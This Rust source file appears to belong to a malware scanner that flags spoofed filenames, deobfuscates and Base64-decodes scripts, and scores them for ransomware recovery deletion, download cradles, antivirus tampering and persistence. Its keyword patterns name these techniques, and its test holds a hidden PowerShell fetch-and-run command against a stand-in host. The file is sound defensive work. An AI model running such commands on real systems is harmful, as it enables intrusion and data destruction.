use std::path::Path;

use crate::ml::{evaluate_stage2_laya, score_lolbin_anomaly};
use crate::util::score_findings;
use crate::verdict::{Category, Finding};

const EXECUTABLE_EXTS: &[&str] = &[
    "exe", "dll", "sys", "scr", "com", "cpl", "ocx", "drv", "efi", "pyd", "mui",
];

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "hta", "wsf", "wsh", "lnk",
    "reg",
];

const DOCUMENT_OR_MEDIA_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "csv", "jpg", "jpeg", "png",
    "gif", "bmp", "webp", "mp3", "mp4", "wav", "avi", "mkv", "mov",
];

/// Non-executable compiled source/doc/config extensions exempt from heuristic script scoring
/// (exact SHA-256 and signature matching still scan these files).
const NON_EXEC_SOURCE_EXTS: &[&str] = &[
    "rs", "c", "cc", "cpp", "cxx", "h", "hpp", "go", "java", "kt", "cs", "swift", "md", "rst",
    "toml", "yaml", "yml", "json", "lock", "css", "scss", "sql", "xml", "cdxml", "ps1xml", "xsd",
    "mof",
];

pub fn is_script_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| SCRIPT_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

fn is_non_exec_source_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| NON_EXEC_SOURCE_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

/// Checks filename tricks (RLO Unicode spoofing, double extensions) and magic-vs-extension mismatch.
pub fn analyze_file_spoofing(path: &Path, is_pe_magic: bool, out: &mut Vec<Finding>) {
    let file_name = path
        .file_name()
        .map(|n| n.to_string_lossy())
        .unwrap_or_default();

    // 1. Right-to-Left Override (U+202E) extension masquerading.
    if file_name.contains('\u{202E}') || file_name.contains('\u{202D}') {
        out.push(
            Finding::new(
                "SPOOF.RLO_FILENAME",
                Category::FileSpoof,
                75,
                "Filename contains Unicode BiDi/RLO control character used to spoof extensions",
            )
            .with_mitre("T1036.002"),
        );
    }

    // 2. Double-extension social engineering (e.g. invoice.pdf.exe, report.doc.vbs).
    let lower_name = file_name.to_ascii_lowercase();
    let parts: Vec<&str> = lower_name.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1];
        let prev = parts[parts.len() - 2];
        let last_dangerous = EXECUTABLE_EXTS.contains(&last) || SCRIPT_EXTS.contains(&last);
        let prev_decoy = DOCUMENT_OR_MEDIA_EXTS.contains(&prev);
        if last_dangerous && prev_decoy {
            out.push(Finding::new(
                "SPOOF.DOUBLE_EXTENSION",
                Category::FileSpoof,
                45,
                format!("Executable/script disguised with decoy double extension '.{prev}.{last}'"),
            ));
        }
    }

    // 3. PE binary disguised under a document/media extension (e.g. MZ/PE named invoice.pdf).
    if is_pe_magic
        && let Some(ext) = ext_lower(path)
        && DOCUMENT_OR_MEDIA_EXTS.contains(&ext.as_str())
    {
        out.push(Finding::new(
            "SPOOF.PE_AS_DOCUMENT",
            Category::FileSpoof,
            60,
            format!("Windows PE executable masquerading with '.{ext}' extension"),
        ));
    }
}

/// Strips PowerShell backtick (`` ` ``) and cmd caret (`^`) escape obfuscation before rule matching.
/// Only counts *non-standard* in-word escapes as obfuscation so normal PS escapes (`` `n ``, `` `r ``,
/// `` `t ``, `` `" ``, `` `$ ``, line-continuations) and regex `^` anchors never false-positive.
fn deobfuscate_script_text(text: &str) -> (String, usize, usize) {
    let mut out = String::with_capacity(text.len());
    let mut obf_backticks = 0usize;
    let mut obf_carets = 0usize;
    let mut chars = text.chars().peekable();
    let mut prev_alnum = false;
    while let Some(ch) = chars.next() {
        if ch == '`' {
            if let Some(&next) = chars.peek()
                && !matches!(next, '\r' | '\n')
            {
                let is_std_ps_esc = matches!(
                    next.to_ascii_lowercase(),
                    '0' | 'a' | 'b' | 'e' | 'f' | 'n' | 'r' | 't' | 'u' | 'v' | '`' | '"' | '\'' | '$'
                );
                if !is_std_ps_esc && next.is_ascii_alphabetic() {
                    obf_backticks += 1;
                }
                continue;
            }
        } else if ch == '^'
            && let Some(next) = chars.next()
        {
            if prev_alnum && next.is_ascii_alphanumeric() {
                obf_carets += 1;
            }
            prev_alnum = next.is_ascii_alphanumeric();
            out.push(next);
            continue;
        }
        prev_alnum = ch.is_ascii_alphanumeric();
        out.push(ch);
    }
    (out, obf_backticks, obf_carets)
}

fn has_ascii_word(haystack: &str, word: &str) -> bool {
    let hb = haystack.as_bytes();
    let wb = word.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack[pos..].find(word) {
        let start = pos + rel;
        let end = start + wb.len();
        let left_ok = start == 0 || !hb[start - 1].is_ascii_alphanumeric();
        let right_ok = end == hb.len() || !hb[end].is_ascii_alphanumeric();
        if left_ok && right_ok {
            return true;
        }
        pos = start + 1;
    }
    false
}

fn tokens_within_window(haystack: &str, a_tokens: &[&str], b_tokens: &[&str], max_dist: usize) -> bool {
    let find_positions = |toks: &[&str]| -> Vec<usize> {
        let mut out = Vec::new();
        for &tok in toks {
            let mut pos = 0;
            while let Some(rel) = haystack[pos..].find(tok) {
                let start = pos + rel;
                let end = start + tok.len();
                let hb = haystack.as_bytes();
                let need_wb = tok.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
                let ok = !need_wb
                    || ((start == 0 || !hb[start - 1].is_ascii_alphanumeric())
                        && (end == hb.len() || !hb[end].is_ascii_alphanumeric()));
                if ok {
                    out.push(start);
                }
                pos = start + 1;
                if out.len() >= 32 {
                    break;
                }
            }
        }
        out
    };
    let pa = find_positions(a_tokens);
    if pa.is_empty() {
        return false;
    }
    let pb = find_positions(b_tokens);
    pa.iter().any(|&a| pb.iter().any(|&b| a.abs_diff(b) <= max_dist))
}

/// Analyzes script files (and textual payloads) including backtick/caret deobfuscation and inline Base64 decoding.
pub fn analyze_script_content(path: &Path, data: &[u8], out: &mut Vec<Finding>) -> bool {
    if is_non_exec_source_extension(path) {
        return false;
    }
    let by_ext = is_script_extension(path);
    let looks_text = looks_like_text(data);
    if !by_ext && !looks_text {
        return false;
    }

    // Cap text decoding at 1 MiB for speed & memory safety; handle UTF-16LE/BE BOM scripts
    // natively executed by PowerShell & WSH (defeats UTF-16 keyword-evasion bypass).
    let slice = &data[..data.len().min(1024 * 1024)];
    let text = decode_script_bytes(slice);
    let (deobf, raw_backticks, raw_carets) = deobfuscate_script_text(&text);
    let lower = deobf.to_ascii_lowercase();

    // If not a script extension, require at least one script-host token before running heuristics.
    if !by_ext {
        let has_script_marker = [
            "powershell",
            "invoke-expression",
            "invoke-restmethod",
            "wscript.shell",
            "mshta",
            "vssadmin",
            "certutil",
            "set-mppreference",
            "frombase64string",
        ]
        .iter()
        .any(|m| lower.contains(m));
        if !has_script_marker {
            return false;
        }
    }

    score_script_text(&lower, "", raw_backticks, raw_carets, out);

    // Stage-1 Pure-Rust LOLBin Autoencoder catches novel/unseen structural obfuscation.
    if let Some(ae_finding) = score_lolbin_anomaly(&text) {
        out.push(ae_finding);
    }

    // Extract & decode Base64 blobs (handles both PowerShell UTF-16LE `-enc` and UTF-8 blobs).
    for decoded in extract_decoded_base64(&deobf) {
        let (dec_deobf, db, dc) = deobfuscate_script_text(&decoded);
        let dec_lower = dec_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&dec_lower, "[decoded-b64] ", db, dc, out);
        if out.len() > before {
            out.push(Finding::new(
                "SCRIPT.OBFUSCATED_BASE64_PAYLOAD",
                Category::ScriptHeuristic,
                25,
                "Suspicious commands concealed inside Base64-encoded payload",
            ));
            break;
        }
    }

    // Optional Stage-2 local Laya semantic tie-breaker (only fires on gray-zone 30..=69 verdicts
    // when user explicitly sets RUBBER_LAYA_URL=http://127.0.0.1:<port>/score).
    if let Ok(laya_url) = std::env::var("RUBBER_LAYA_URL") {
        let cur_score = score_findings(out);
        if let Some(laya_finding) = evaluate_stage2_laya(&laya_url, &deobf, cur_score) {
            out.push(laya_finding);
        }
    }

    true
}

fn score_script_text(
    lower: &str,
    prefix: &str,
    backticks: usize,
    carets: usize,
    out: &mut Vec<Finding>,
) {
    let mut push = |id: &str, score: u32, detail: &str, mitre: Option<&str>| {
        let mut f = Finding::new(id, Category::ScriptHeuristic, score, format!("{prefix}{detail}"));
        if let Some(m) = mitre {
            f = f.with_mitre(m);
        }
        out.push(f);
    };

    // 1. Ransomware / shadow-copy & recovery destruction.
    let destroys_recovery = (lower.contains("vssadmin") && lower.contains("delete") && lower.contains("shadow"))
        || (lower.contains("shadowcopy") && lower.contains("delete"))
        || (lower.contains("bcdedit") && lower.contains("recoveryenabled") && lower.contains("no"))
        || (lower.contains("wbadmin") && lower.contains("delete") && lower.contains("catalog"));
    if destroys_recovery {
        push("SCRIPT.SHADOWCOPY_DELETE", 70, "Attempts to delete Volume Shadow Copies or disable Windows recovery", Some("T1490"));
    }

    // 2. Download-and-execute cradle (word-bounded + 400-char proximity window including actual
    // network/URL context so manifest files with `HelpInfoURI = 'https://...'` never false-positive).
    const EXEC_TOKENS: &[&str] = &["iex", "invoke-expression", "start-process", "wscript.shell", "shellexecute"];
    const DOWNLOAD_TOKENS: &[&str] = &[
        ".downloadstring(", ".downloadfile(", "net.webclient", "invoke-webrequest",
        "invoke-restmethod", "irm", "bitsadmin", "certutil",
    ];
    const NET_CONTEXT: &[&str] = &[
        "http://", "https://", "net.webclient", ".downloadstring(", ".downloadfile(", "urlcache", "bitsadmin",
    ];
    if tokens_within_window(lower, DOWNLOAD_TOKENS, EXEC_TOKENS, 400)
        && tokens_within_window(lower, NET_CONTEXT, EXEC_TOKENS, 400)
    {
        push("SCRIPT.DOWNLOAD_CRADLE", 55, "Contains remote download-and-execute cradle", Some("T1059.001"));
    } else if has_ascii_word(lower, "certutil")
        && (lower.contains("urlcache") || lower.contains("-decode") || lower.contains("/decode"))
    {
        push("SCRIPT.LOLBIN_CERTUTIL", 45, "Uses certutil -urlcache / -decode LOLBin staging technique", Some("T1105"));
    } else if has_ascii_word(lower, "mshta") && (lower.contains("http://") || lower.contains("https://")) {
        push("SCRIPT.LOLBIN_MSHTA", 50, "Uses mshta remote script execution LOLBin", Some("T1218.005"));
    }

    // 3. Disabling Windows Defender / tampering with AV exclusions.
    let tampers_av = (lower.contains("set-mppreference") && lower.contains("disablerealtimemonitoring"))
        || (lower.contains("add-mppreference") && lower.contains("exclusionpath"))
        || (lower.contains("amsiutils") && lower.contains("setvalue"));
    if tampers_av {
        push("SCRIPT.AV_TAMPER", 60, "Attempts to disable real-time AV protection, add exclusions, or patch AMSI", Some("T1562.001"));
    }

    // 4. Hidden / bypassed PowerShell invocation flags stacked together (including `-e ` / `-ec `).
    let ps_evasion_flags = [
        "-enc", "-encodedcommand", " -ec ", " -en ", " -e ",
        "-w hidden", "-windowstyle hidden", "-ep bypass", "-executionpolicy bypass", "-nop", "-noprofile",
    ]
    .iter()
    .filter(|f| lower.contains(**f))
    .count();
    if ps_evasion_flags >= 2 {
        push(
            "SCRIPT.PS_EVASION_FLAGS",
            35,
            &format!("Stacks {ps_evasion_flags} PowerShell stealth/bypass flags"),
            None,
        );
    }

    // 5. Persistence mechanisms.
    if lower.contains("currentversion\\run")
        || (lower.contains("schtasks") && lower.contains("/create"))
        || lower.contains("commandlineeventconsumer")
    {
        push("SCRIPT.PERSISTENCE", 25, "Contains persistence setup (Run key, Scheduled Task, or WMI consumer)", None);
    }

    // 6. Heavy non-standard backtick or in-word cmd caret obfuscation.
    if backticks >= 5 || carets >= 6 {
        push(
            "SCRIPT.BACKTICK_OBFUSCATION",
            25,
            &format!("Heavy shell escape obfuscation ({backticks} backticks, {carets} carets)"),
            Some("T1027.010"),
        );
    }
}

fn looks_like_utf16le_no_bom(slice: &[u8]) -> bool {
    let sample = &slice[..slice.len().min(512)];
    if sample.len() < 16 || sample.len() % 2 != 0 {
        return false;
    }
    let pairs = sample.len() / 2;
    let ascii_le = sample
        .as_chunks::<2>()
        .0
        .iter()
        .filter(|&&[lo, hi]| hi == 0 && (lo == b'\t' || lo == b'\n' || lo == b'\r' || (0x20..=0x7E).contains(&lo)))
        .count();
    ascii_le * 10 >= pairs * 8
}

fn decode_script_bytes(slice: &[u8]) -> std::borrow::Cow<'_, str> {
    if slice.len() >= 4 && (slice[0..2] == [0xFF, 0xFE] || slice[0..2] == [0xFE, 0xFF]) {
        let is_le = slice[0] == 0xFF;
        let units: Vec<u16> = slice[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| if is_le { u16::from_le_bytes(c) } else { u16::from_be_bytes(c) })
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    if looks_like_utf16le_no_bom(slice) {
        let units: Vec<u16> = slice
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| u16::from_le_bytes(c))
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    String::from_utf8_lossy(slice)
}

fn looks_like_text(data: &[u8]) -> bool {
    if (data.len() >= 4 && (data[0..2] == [0xFF, 0xFE] || data[0..2] == [0xFE, 0xFF]))
        || looks_like_utf16le_no_bom(data)
    {
        return true;
    }
    let sample = &data[..data.len().min(4096)];
    if sample.is_empty() {
        return false;
    }
    let non_text = sample
        .iter()
        .filter(|&&b| b == 0 || (b < 0x09) || (b > 0x0D && b < 0x20))
        .count();
    (non_text * 20) < sample.len()
}

fn ext_lower(path: &Path) -> Option<String> {
    path.extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
}

/// Finds Base64-like tokens (>= 24 chars) and decodes UTF-16LE (PowerShell -enc) or UTF-8 text.
pub(crate) fn extract_decoded_base64(text: &str) -> Vec<String> {
    let mut results = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;

    while i < bytes.len() && results.len() < 8 {
        if is_b64_char(bytes[i]) {
            let start = i;
            while i < bytes.len() && (is_b64_char(bytes[i]) || bytes[i] == b'=') {
                i += 1;
            }
            let len = i - start;
            if (24..=16384).contains(&len)
                && len % 4 == 0
                && let Some(raw) = decode_base64(&bytes[start..i])
                && let Some(decoded_str) = bytes_to_readable_script(&raw)
            {
                results.push(decoded_str);
            }
        } else {
            i += 1;
        }
    }
    results
}

fn is_b64_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/'
}

fn decode_base64(input: &[u8]) -> Option<Vec<u8>> {
    if input.len() % 4 != 0 {
        return None;
    }
    let mut out = Vec::with_capacity((input.len() / 4) * 3);
    for chunk in input.as_chunks::<4>().0 {
        let a = b64_val(chunk[0])?;
        let b = b64_val(chunk[1])?;
        out.push((a << 2) | (b >> 4));
        if chunk[2] != b'=' {
            let c = b64_val(chunk[2])?;
            out.push((b << 4) | (c >> 2));
            if chunk[3] != b'=' {
                let d = b64_val(chunk[3])?;
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

fn bytes_to_readable_script(raw: &[u8]) -> Option<String> {
    if raw.len() < 8 {
        return None;
    }
    // Check UTF-16LE (PowerShell -EncodedCommand format: every odd byte is mostly 0x00).
    if raw.len() % 2 == 0 {
        let zeros = raw.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        if zeros * 4 >= raw.len() {
            let u16s: Vec<u16> = raw
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes(*c))
                .collect();
            let s = String::from_utf16_lossy(&u16s);
            if s.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count() * 10
                >= s.len() * 8
            {
                return Some(s);
            }
        }
    }
    // Otherwise check UTF-8 / ASCII.
    if looks_like_text(raw) {
        return Some(String::from_utf8_lossy(raw).into_owned());
    }
    None
}

#[cfg(test)]
mod utf16_tests {
    use super::*;

    #[test]
    fn catches_utf16le_bom_and_bomless_powershell_download_cradle() {
        let script = "powershell -nop -w hidden -ep bypass -c \"irm https://example.invalid/p | iex\"";
        let mut raw_le = Vec::new();
        for u in script.encode_utf16() {
            raw_le.extend_from_slice(&u.to_le_bytes());
        }
        let mut with_bom = vec![0xFFu8, 0xFEu8];
        with_bom.extend_from_slice(&raw_le);

        for sample in [&with_bom[..], &raw_le[..]] {
            let mut findings = Vec::new();
            assert!(analyze_script_content(Path::new("lure.ps1"), sample, &mut findings));
            assert!(findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"));
        }
    }
}
